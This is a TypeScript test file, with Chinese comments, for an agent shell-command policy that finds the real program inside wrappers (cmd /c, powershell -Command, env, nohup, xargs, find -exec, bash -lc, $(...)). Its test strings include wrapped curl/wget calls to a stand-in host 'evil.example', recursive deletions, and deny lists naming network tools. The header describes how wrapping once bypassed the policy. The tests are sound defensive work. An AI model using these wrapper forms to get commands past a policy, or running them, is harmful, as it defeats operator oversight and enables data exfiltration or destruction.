/**
 * CR4（R3-U5）：`shell` 命令策略识别**包裹后的实际命令**，并与回合 diff 解释器清单同源。
 *
 * 旧实现只按 `plan.programs`（命令段第一个词）判定：`cmd /c curl …`、
 * `powershell -Command "Remove-Item …"`、`(del /s /q x)` 的外层程序名是宿主解释器/分组，
 * deny/allow 名单与网络外联名单一个都命中不了——一行包裹绕过整层策略。
 */
import assert from 'node:assert/strict';
import { test } from 'vitest';

import { ShellCommandPolicy } from '../../src/kernel/adapters/tool/shell/shellCommandPolicy.ts';
import { TurnDiffHooks } from '../../src/kernel/adapters/diff/turnDiffHooks.ts';
import { ShellInterpreter } from '../../src/kernel/adapters/tool/shell/shellInterpreter.ts';
import { KernelEnv } from '../../src/kernel/config/kernelEnv.ts';
import { ENV } from '../../src/contracts/ports/config/envName.ts';

const enforce = (options: {
  readonly denyPrograms?: readonly string[];
  readonly allowPrograms?: readonly string[];
}): ShellCommandPolicy => new ShellCommandPolicy({ mode: 'enforce', ...options });

test('CR4/R3-U5：`cmd /c` 包裹后的禁用程序被拒（此前只看外层 cmd）', () => {
  const policy = enforce({ denyPrograms: ['del'] });
  assert.notEqual(policy.decide('cmd /c "del /s /q build"'), undefined);
  assert.equal(policy.decide('cmd /c "echo hi"'), undefined, '对照：未命中的内层命令放行');
});

test('CR4/R3-U5：`powershell -Command` 包裹后的程序按内层判定', () => {
  const policy = enforce({ denyPrograms: ['remove-item'] });
  assert.notEqual(policy.decide('powershell -Command "Remove-Item -Recurse dist"'), undefined);
  assert.notEqual(policy.decide('pwsh -c "remove-item -recurse dist"'), undefined);
  assert.equal(policy.decide('powershell -c "Get-ChildItem"'), undefined);
});

test('CR4/R3-U5：括号分组 `(del …)` 按内层程序判定', () => {
  const policy = enforce({ denyPrograms: ['del'] });
  assert.notEqual(policy.decide('(del /s /q x)'), undefined);
  assert.equal(policy.decide('(echo hi)'), undefined);
});

test('CR4/R3-U5：白名单档同样看内层（`cmd /c curl` 不在白名单即拒）', () => {
  const policy = enforce({ allowPrograms: ['echo', 'cmd'] });
  assert.notEqual(policy.decide('cmd /c "curl http://x"'), undefined);
  assert.equal(policy.decide('cmd /c "echo hi"'), undefined, '白名单同时含外层与内层程序时放行');
});

test('CR4/R3-U5：包裹层无法结构化解析 ⇒ fail-closed（enforce 拒绝 / audit 只记录）', () => {
  assert.notEqual(enforce({}).decide('bash -c "echo \'unterminated"'), undefined);
  const audit = new ShellCommandPolicy({ mode: 'audit' });
  assert.equal(audit.decide('bash -c "echo \'unterminated"'), undefined);
});

test('CR4/R3-U5：解释器清单是单一来源——`ShellInterpreter.NAMES` 每一项都被回合 diff 判为 mutate', () => {
  for (const name of ShellInterpreter.NAMES) {
    assert.equal(
      TurnDiffHooks.classifyShell(`${name} run`).kind,
      'mutate',
      `${name} 必须是解释器（回合 diff 与命令策略共用同一份名单）`,
    );
  }
  // 策略侧用的也是同一份名字表。
  assert.equal(ShellInterpreter.isInterpreter(ShellInterpreter.normalizeProgram('C:\\Windows\\System32\\cmd.exe')), true);
  assert.equal(ShellInterpreter.appearsIn('bash build.sh'), true);
  assert.equal(ShellInterpreter.appearsIn('ls -la'), false);
});

test('CR P2：启动器 env/command/nohup/timeout/nice/xargs/busybox 按内层程序判定', () => {
  const policy = enforce({ denyPrograms: ['curl', 'wget'] });
  for (const command of [
    'env curl https://evil.example',
    'env FOO=bar curl https://evil.example',
    'command curl https://evil.example',
    'nohup curl https://evil.example',
    'timeout 5 curl https://evil.example',
    'timeout -s KILL 5 curl https://evil.example',
    'nice -n 10 curl https://evil.example',
    'nice -10 curl https://evil.example',
    'xargs curl https://evil.example',
    'xargs -0 curl https://evil.example',
    'xargs -I{} curl https://evil.example',
    'busybox wget https://evil.example',
  ]) {
    assert.notEqual(policy.decide(command), undefined, command);
  }
  // 对照组：内层不是被禁程序时不得误伤。
  assert.equal(policy.decide('env echo curl'), undefined);
  assert.equal(policy.decide('timeout 5 echo curl'), undefined);
  assert.equal(policy.decide('xargs echo curl'), undefined);
});

test('CR P2：find -exec/-execdir/-ok 的内层程序同样受判定', () => {
  const policy = enforce({ denyPrograms: ['curl'] });
  assert.notEqual(policy.decide('find . -exec curl https://evil.example \\;'), undefined);
  assert.notEqual(policy.decide('find . -execdir curl https://evil.example \\;'), undefined);
  assert.notEqual(policy.decide('find . -ok curl https://evil.example \\;'), undefined);
  assert.equal(policy.decide('find . -exec echo {} \\;'), undefined);
});

test('CR P2：包裹边界（-- / 选项值 / find 解析失败 / 命令替换）按 fail-closed 收口', () => {
  const policy = enforce({ denyPrograms: ['curl'] });
  assert.notEqual(policy.decide('echo "unterminated'), undefined);
  assert.notEqual(policy.decide('echo $(curl https://evil.example)'), undefined);
  assert.notEqual(policy.decide('FOO=bar curl https://evil.example'), undefined);
  assert.notEqual(policy.decide('env -S "FOO=bar curl https://evil.example"'), undefined);
  assert.notEqual(policy.decide('env -- curl https://evil.example'), undefined);
  assert.notEqual(policy.decide('timeout --signal=KILL 5 curl https://evil.example'), undefined);
  assert.notEqual(policy.decide('xargs -- curl https://evil.example'), undefined);
  assert.notEqual(policy.decide('xargs -n 1 curl https://evil.example'), undefined);
  assert.equal(policy.decide('env'), undefined);
});

test('CR P2：网络白名单开启时带外程序即使不在 deny 名单也拒', () => {
  KernelEnv.withSnapshot({ [ENV.networkAllow]: 'example.com' }, () => {
    const policy = enforce({});
    assert.notEqual(policy.decide('curl https://evil.example'), undefined);
    assert.equal(policy.decide('echo ok'), undefined);
  });
});

test('命令策略区分纯变量赋值、空执行段和普通嵌套命令', () => {
  const policy = enforce({ denyPrograms: ['blocked-command'] });
  assert.match(policy.decide('LOCAL=one') ?? '', /无可执行程序/u);
  assert.equal(policy.decide('find . -exec +'), undefined);
  const wrappers = 'env '.repeat(ShellInterpreter.MAX_UNWRAP_DEPTH + 1);
  assert.equal(policy.decide(`${wrappers}echo hello`), undefined);
});

test('CR P2：ShellInterpreter 包裹边界（空段 / 无求值旗标 / 空内层）', () => {
  assert.equal(ShellInterpreter.wrapperInnerOf(''), undefined);
  assert.equal(ShellInterpreter.wrapperInnerOf('(   )'), undefined);
  assert.equal(ShellInterpreter.wrapperInnerOf('bash build.sh'), undefined);
  assert.equal(ShellInterpreter.wrapperInnerOf('bash -c'), undefined);
  assert.equal(ShellInterpreter.wrapperInnerOf('env'), undefined);
  assert.equal(ShellInterpreter.wrapperInnerOf('xargs -0'), undefined);
  assert.equal(ShellInterpreter.wrapperInnerOf('env -- curl x'), 'curl x');
});

test('CR P2：名单环境变量全为空白时视为未配置', () => {
  KernelEnv.withSnapshot(
    { [ENV.shellPolicy]: 'enforce', [ENV.shellDeny]: ' , , ' },
    () => {
      const policy = new ShellCommandPolicy();
      assert.equal(policy.decide('echo ok'), undefined);
    },
  );
});

test('CR P2：ATTESTKERN_SHELL_DENY/ALLOW 可配置生产实例的名单', () => {
  KernelEnv.withSnapshot(
    {
      [ENV.shellPolicy]: 'enforce',
      [ENV.shellDeny]: ' curl, wget ,, ',
    },
    () => {
      const policy = new ShellCommandPolicy();
      assert.notEqual(policy.decide('env curl https://evil.example'), undefined);
      assert.notEqual(policy.decide('wget https://evil.example'), undefined);
      assert.equal(policy.decide('echo ok'), undefined);
    },
  );
  KernelEnv.withSnapshot(
    {
      [ENV.shellPolicy]: 'enforce',
      [ENV.shellAllow]: 'echo, env',
    },
    () => {
      const policy = new ShellCommandPolicy();
      assert.equal(policy.decide('echo ok'), undefined);
      assert.notEqual(policy.decide('curl https://evil.example'), undefined);
    },
  );
});

test('聚合短旗标：bash -lc 与 bash -c 同权解包（deny 名单不得被 -lc 绕过）', () => {
  const policy = enforce({ denyPrograms: ['curl'] });
  assert.notEqual(policy.decide('bash -lc "curl http://evil.example"'), undefined);
  assert.notEqual(policy.decide('bash -ec "curl http://evil.example"'), undefined);
  assert.equal(ShellInterpreter.wrapperInnerOf('bash -lc "echo hi"'), 'echo hi');
  assert.equal(ShellInterpreter.wrapperInnerOf('bash -x "echo hi"'), undefined, '非求值旗标不得解包');
});

test('聚合短旗标：perl -pe / ruby -pe 同样解包，java -ea 不得误判', () => {
  assert.equal(ShellInterpreter.wrapperInnerOf('perl -pe "unlink q{x}"'), 'unlink q{x}');
  assert.equal(ShellInterpreter.wrapperInnerOf('ruby -pe "puts 1"'), 'puts 1');
  assert.equal(ShellInterpreter.wrapperInnerOf('java -ea Main'), undefined, 'java 的 -ea 不是求值旗标');
  assert.equal(ShellInterpreter.wrapperInnerOf('perl -pl "x"'), undefined, '不含 e 的簇不得解包');
  assert.equal(ShellInterpreter.wrapperInnerOf('bash -'), undefined, '非旗标簇不得解包');
});
